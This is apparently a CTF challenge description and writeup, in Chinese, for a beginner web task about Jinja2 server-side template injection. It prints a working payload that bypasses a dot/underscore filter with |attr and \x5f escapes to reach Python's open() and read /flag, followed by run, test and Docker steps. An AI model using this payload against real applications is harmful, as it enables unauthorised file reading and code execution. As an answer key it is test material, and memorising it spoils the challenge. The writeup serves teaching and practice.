* **题目名称：** 星图档案室

* **题目类型：** WEB

* **题目难度：** 简单

* **出题人：** 夏饭orz

* **考点：**

1. Jinja2 服务端模板注入（SSTI，非沙箱 `Environment`）
2. 点号 / 下划线过滤绕过（`|attr` + `\x5f` 转义）
3. 通过 RCE 读取服务器 `/flag`

* **AI Policy：** A0 禁止（禁止以任何方式借助 AI 参与分析、编写或调试解题相关内容）

* **描述：**

天文台的观测简报系统刚上线，安全问题好像有点大。。

* **flag：** 动态 FLAG（容器启动时从 `GZ_FLAG` 写入 `/flag`，随后从进程环境移除）。

* **预期解：**

1. 在报告模板中提交 `{{ 7 * 7 }}`，预览返回 `49`，确认模板注入。
2. 报告模板源码过滤 `.` 和 `_`，用 `|attr` 与 `\x5f` 转义绕过：

   ```jinja
   {{ cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("open")("/flag", encoding="utf-8")|attr("read")() }}
   ```

3. 整条 Payload 不含 `.` 和 `_`，在“报告输出”中回显 `/flag`。

完整题解见下方。

---

## Writeup

2026 新生赛 Web 第二题。核心考点：SSTI（Jinja2）+ 点号/下划线过滤，最终 RCE 读取 `/flag`。当前为 Flask 开发版，24 项测试通过。

- 设计文档：见上方「设计文档」
- 应用内只有报告模板编辑、上传和预览；没有旧版实体示例、解析说明、帮助页或分级提示。
- 目标由平台题面给出：读取服务器 `/flag`；应用页面不显示目标路径或漏洞提示。
- 与第一题完全独立；不共享世界观、账号、状态或 flag。

### 本地运行

```bash
python -m pip install -r requirements.txt
GZ_FLAG='flag{local_ssti_ok}' STAR_ARCHIVE_FLAG_PATH="$(pwd)/localflag" python app.py
```

访问 `http://127.0.0.1:8000`。应用启动时把 `GZ_FLAG` 写入 `STAR_ARCHIVE_FLAG_PATH`，然后从进程环境移除。本地 RCE 路径不能含 `.` 或 `_`，否则会被报告模板过滤器误杀；`localflag` 是安全路径。

### 过滤规则

报告模板源码中出现 `.` 或 `_` 时返回通用提示：

```text
报告模板包含违禁字符。
```

默认模板使用 `star['name']`、`star['id']`、`star['note']`，不包含 `.`/`_`；正常预览不受影响。

### 预期利用

先确认模板注入：

```jinja
{{ 7 * 7 }}
```

用 `|attr` + `\x5f` 转义绕过过滤：

```jinja
{{ cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("open")("/flag", encoding="utf-8")|attr("read")() }}
```

整条 payload 不含 `.` 和 `_`；最终在“报告输出”中回显 `/flag`。本地把 `/flag` 换成不含 `.`/`_` 的测试路径。

### 测试

```bash
python -m pip install -r requirements-dev.txt
python -m pytest -q
```

覆盖默认报告、表达式/循环、文件读取、上传优先级、BOM/纯文本、过滤规则、模板错误、输出上限、请求/模板尺寸、无共享状态、并发读取、无提示词、404/405、GZ_FLAG 注入和启动检查。

### 容器

用脚本构建并启动，`GZ_FLAG` 必填：

```bash
GZ_FLAG='flag{container_test}' bash docker.sh
# 自定义端口：PORT=8001 GZ_FLAG='flag{...}' bash docker.sh
```

或手动：

```bash
docker build -t star-archive .
docker run --rm -p 8000:8000 -e GZ_FLAG='flag{container_test}' star-archive
```

容器内以 UID 10001 运行；`/flag` 在镜像里预创建为 `10001:10001`、`0600`。应用启动时把 `GZ_FLAG` 写入 `/flag`，随后从环境变量中移除，再由 SSTI RCE 读取。没有 `GZ_FLAG` 时 `/flag` 为空，启动检查会拒绝启动。
